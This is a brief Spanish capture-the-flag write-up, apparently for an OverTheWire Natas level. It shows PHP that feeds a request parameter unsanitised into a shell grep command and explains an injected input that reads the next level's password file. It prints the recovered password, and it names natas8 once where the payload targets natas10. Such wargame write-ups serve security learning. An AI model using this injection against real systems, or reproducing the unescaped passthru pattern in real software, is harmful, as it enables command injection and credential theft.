Aca vemos en el codigo fuente
`<?   $key = "";      if(array_key_exists("needle", $_REQUEST)) {    $key = $_REQUEST["needle"];   }      if($key != "") {    passthru("grep -i $key dictionary.txt");   }   ?>`

Vemos que nos devuelven las palabras que contengan lo que pongamos como input que se encuentren en el archivo dictionary.txt. 
Notemos ese comando de bash que se corre: "grep -i $key dictionary.txt" nosotros podriamos ingresar un input tal que modifique la query para revisar el archivo /etc/natas_webpass/natas8
Podemos ingresar algo como "a /etc/natas_webpass/natas10 &" de esta forma el comando quedaria 
"grep -i a /etc/natas_webpass/natas10 & dictionary.txt" con esto le decimos que busque lo que contenga la letra "a" dentro de ese archivo y el & (and) es para que dictionary.txt quede por fuera del grep.

Con esto encontramos la pass para el proximo user
t7I5VHvpa14sJTUGV0cbEsbYfFP2dmOu